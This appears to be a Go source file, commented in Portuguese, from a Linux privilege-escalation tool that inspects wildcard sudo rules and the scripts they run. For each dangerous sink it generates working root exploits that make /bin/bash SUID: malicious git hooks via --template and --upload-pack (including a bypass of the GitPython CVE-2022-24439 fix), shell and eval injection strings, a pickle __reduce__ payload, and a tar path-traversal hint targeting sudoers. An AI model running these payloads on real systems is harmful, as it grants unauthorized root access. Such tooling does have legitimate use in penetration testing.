package main

import (
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"strings"
)

func regraComArgumentoFixo(alvoUser string, campos []string, nopass bool) (Achado, string, bool) {
	if len(campos) < 2 || !strings.HasPrefix(campos[0], "/") {
		return Achado{}, "", false
	}

	curinga := false
	var script string
	for _, c := range campos[1:] {
		if c == "*" || strings.HasSuffix(c, "*") {
			curinga = true
			continue
		}
		if script == "" && strings.HasPrefix(c, "/") {
			script = c
		}
	}

	sev := "med"
	det := fmt.Sprintf("sudo (%s) sobre o comando fixo %q", alvoUser, strings.Join(campos, " "))
	ftype := "privesc-sudo-argfixo"
	var cmds []string

	if curinga {
		ftype = "privesc-sudo-curinga"
		sev = "high"
		if nopass {
			sev = "crit"
		}
		det = fmt.Sprintf("sudo (%s) sobre %q com curinga no fim", alvoUser, strings.Join(campos, " "))
		if nopass {
			det += " sem senha"
		}
		det += " — você controla argumentos extras de um programa que roda como root. " +
			"O GTFOBins do interpretador NÃO se aplica: o sudoers casa o argv inteiro. " +
			"Leia o script e procure por argv que vire comando, opção de ferramenta externa, " +
			"caminho de arquivo ou entrada de desserialização"
		if script != "" {
			cmds = append(cmds, "cat "+script)
		}
	}

	alvo := script
	if alvo == "" {
		alvo = campos[0]
	}
	interp := ""
	if campos[0] != alvo {
		interp = campos[0]
	}
	return Achado{
		FType: ftype, Sev: sev,
		Title:  "sudo com argumento fixo: " + filepath.Base(alvo),
		Detail: det, Cmds: cmds,
		Fonte: "sudo -n -l", Alvo: alvo, Var: interp,
	}, script, true
}

type sinkScript struct {
	nome   string
	ftype  string
	re     *regexp.Regexp
	extra  *regexp.Regexp
	sev    string
	cmds   func(invoc, script string) []string
	detail string
}

var sinksSudoScript = []sinkScript{
	{
		nome:  "GitPython clone_from(multi_options=...)",
		ftype: "privesc-gitpython-multioptions",
		re:    regexp.MustCompile(`(?i)clone_from\s*\(`),
		extra: regexp.MustCompile(`(?i)multi_options`),
		sev:   "crit",
		detail: "o script passa argumentos do argv para Repo.clone_from(multi_options=...), " +
			"que vira opção do `git clone` executado como root (CVE-2022-24439). " +
			"ATENÇÃO à versão: GitPython >= 3.1.30 recusa --upload-pack, --config, -c e -u " +
			"(erro `--upload-pack is not allowed, use allow_unsafe_options=True`). " +
			"A blocklist mira o TRANSPORTE e deixa passar --template=<dir>, que copia os hooks " +
			"do diretório para o repo clonado: o hook post-checkout roda como root ao final do " +
			"clone. Medido na trainer-03 contra GitPython 3.1.44 + git 2.53.0. " +
			"O repo de origem precisa de PELO MENOS UM COMMIT na branch pedida — repositório " +
			"vazio clona sem checkout e o hook nunca dispara",
		cmds: func(invoc, script string) []string {
			return []string{
				"printf '#!/bin/bash\\nchmod +s /bin/bash\\n' > /var/tmp/pwn.sh && chmod +x /var/tmp/pwn.sh && " +
					"git init -q -b main /var/tmp/r && " + invoc + " /var/tmp/r main '--upload-pack=/var/tmp/pwn.sh --no-local'",
				"mkdir -p /var/tmp/tpl/hooks && printf '#!/bin/bash\\nchmod +s /bin/bash\\n' > /var/tmp/tpl/hooks/post-checkout && " +
					"chmod +x /var/tmp/tpl/hooks/post-checkout && git init -q -b main /var/tmp/r && " +
					"cd /var/tmp/r && git config user.email a@a.io && git config user.name a && " +
					"echo x > f && git add f && git commit -qm i && " +
					invoc + " /var/tmp/r main '--template=/var/tmp/tpl'",
			}
		},
	},
	{
		nome:  "git clone com opção vinda do argv",
		ftype: "privesc-git-clone-argv",
		re:    regexp.MustCompile(`(?i)["']clone["']|git\s+clone`),
		extra: regexp.MustCompile(`(?i)(sys\.argv|argv\[|\$\{?[0-9@*]|shell\s*=\s*True)`),
		sev:   "high",
		detail: "o script monta um `git clone` com argumento do argv: --template=<dir> instala " +
			"hooks (post-checkout roda no fim do clone) e --upload-pack=<cmd> executa comando " +
			"quando o transporte não é local",
		cmds: func(invoc, script string) []string {
			return []string{
				"mkdir -p /var/tmp/tpl/hooks && printf '#!/bin/bash\\nchmod +s /bin/bash\\n' > /var/tmp/tpl/hooks/post-checkout && " +
					"chmod +x /var/tmp/tpl/hooks/post-checkout && echo 'use --template=/var/tmp/tpl no argumento livre de ' " + script,
			}
		},
	},
	{
		nome:  "os.system / subprocess shell=True com argv",
		ftype: "privesc-script-shell-argv",
		re:    regexp.MustCompile(`(?i)(os\.system\s*\(|shell\s*=\s*True|os\.popen\s*\()`),
		extra: regexp.MustCompile(`(?i)(sys\.argv|argv\[)`),
		sev:   "crit",
		detail: "o script concatena argv dentro de um shell executado como root: injeção de " +
			"comando direta (`;`, `$(...)`, backtick) no argumento livre",
		cmds: func(invoc, script string) []string {
			return []string{invoc + " '; chmod +s /bin/bash;'", invoc + " \"$(chmod +s /bin/bash)\""}
		},
	},
	{
		nome:   "eval/exec de argv",
		ftype:  "privesc-script-eval-argv",
		re:     regexp.MustCompile(`(?i)(^|\W)(eval|exec)\s*\(`),
		extra:  regexp.MustCompile(`(?i)(sys\.argv|argv\[)`),
		sev:    "crit",
		detail: "o script avalia argv como código, executado como root",
		cmds: func(invoc, script string) []string {
			return []string{invoc + " '__import__(\"os\").system(\"chmod +s /bin/bash\")'"}
		},
	},
	{
		nome:  "desserialização de arquivo indicado pelo argv",
		ftype: "privesc-script-desserializacao",
		re:    regexp.MustCompile(`(?i)(pickle\.loads?|yaml\.load\s*\(|yaml\.unsafe_load|jsonpickle|marshal\.loads?)`),
		extra: regexp.MustCompile(`(?i)(sys\.argv|argv\[|open\s*\()`),
		sev:   "crit",
		detail: "o script desserializa como root um arquivo que o argv escolhe: " +
			"pickle e yaml.load inseguro executam código na carga",
		cmds: func(invoc, script string) []string {
			return []string{"python3 -c 'import pickle,os;open(\"/var/tmp/p.pkl\",\"wb\").write(pickle.dumps(type(\"x\",(object,),{\"__reduce__\":lambda s:(os.system,(\"chmod +s /bin/bash\",))})()))' && sudo " + script + " /var/tmp/p.pkl"}
		},
	},
	{
		nome:  "extração de arquivo indicado pelo argv",
		ftype: "privesc-script-extracao",
		re:    regexp.MustCompile(`(?i)(tarfile\.open|\.extractall\s*\(|zipfile\.ZipFile|shutil\.unpack_archive)`),
		extra: regexp.MustCompile(`(?i)(sys\.argv|argv\[)`),
		sev:   "high",
		detail: "o script extrai como root um arquivo que o argv escolhe: entrada com caminho " +
			"`../` ou link simbólico grava fora do destino (path traversal de tar/zip)",
		cmds: func(invoc, script string) []string {
			return []string{"# monte um tar com membro ../../etc/sudoers.d/x e passe para: sudo " + script + " <tar>"}
		},
	},
}

func analisarScriptSudo(script, invoc string) []Achado {
	if script == "" {
		return nil
	}
	if invoc == "" {
		invoc = "sudo " + script
	}
	b, err := os.ReadFile(script)
	if err != nil {
		return nil
	}
	corpo := string(b)

	var out []Achado
	for _, s := range sinksSudoScript {
		if !s.re.MatchString(corpo) {
			continue
		}
		if s.extra != nil && !s.extra.MatchString(corpo) {
			continue
		}
		out = append(out, Achado{
			FType: s.ftype, Sev: s.sev,
			Title:  "sink em script de sudo: " + s.nome,
			Detail: script + ": " + s.detail,
			Cmds:   s.cmds(invoc, script),
			Fonte:  "sudo -l + leitura de " + script,
			Alvo:   script,
		})
	}
	return out
}

func (c *coletor) checarScriptsDeSudo() {
	vistos := map[string]bool{}
	for _, a := range c.achados {
		if a.FType != "privesc-sudo-curinga" || a.Alvo == "" || vistos[a.Alvo] {
			continue
		}
		vistos[a.Alvo] = true

		achados := analisarScriptSudo(a.Alvo, invocacaoSudo(a))
		if len(achados) > 0 {
			for _, n := range achados {
				n.Var = a.Var
				if a.Sev != "crit" && n.Sev == "crit" {
					n.Sev = "high"
					n.Detail += " (a regra de sudo EXIGE senha: o vetor só é acionável com ela)"
				}
				c.add(n)
			}
			continue
		}
		if _, err := os.ReadFile(a.Alvo); err != nil {
			c.add(Achado{
				FType: "privesc-sudo-curinga-ilegivel", Sev: "med",
				Title:  "script de sudo ilegível: " + filepath.Base(a.Alvo),
				Detail: a.Alvo + " roda como root com argumento seu, mas não pôde ser lido (" + err.Error() + "): analise por outro meio",
				Fonte:  "sudo -l + leitura", Alvo: a.Alvo,
			})
			continue
		}
		c.add(Achado{
			FType: "privesc-sudo-curinga-sem-sink", Sev: "med",
			Title: "script de sudo sem sink conhecido: " + filepath.Base(a.Alvo),
			Detail: a.Alvo + " roda como root com argumento seu e nenhum sink do catálogo casou. " +
				"LEIA o script: procure argv virando caminho de arquivo, opção de ferramenta externa, " +
				"nome de módulo importado, template ou entrada de parser",
			Cmds:  []string{"cat " + a.Alvo, invocacaoSudo(a) + " <argumento>"},
			Fonte: "sudo -l + leitura de " + a.Alvo, Alvo: a.Alvo,
		})
	}
}

func invocacaoSudo(a Achado) string {
	if a.Var != "" {
		return "sudo " + a.Var + " " + a.Alvo
	}
	return "sudo " + a.Alvo
}
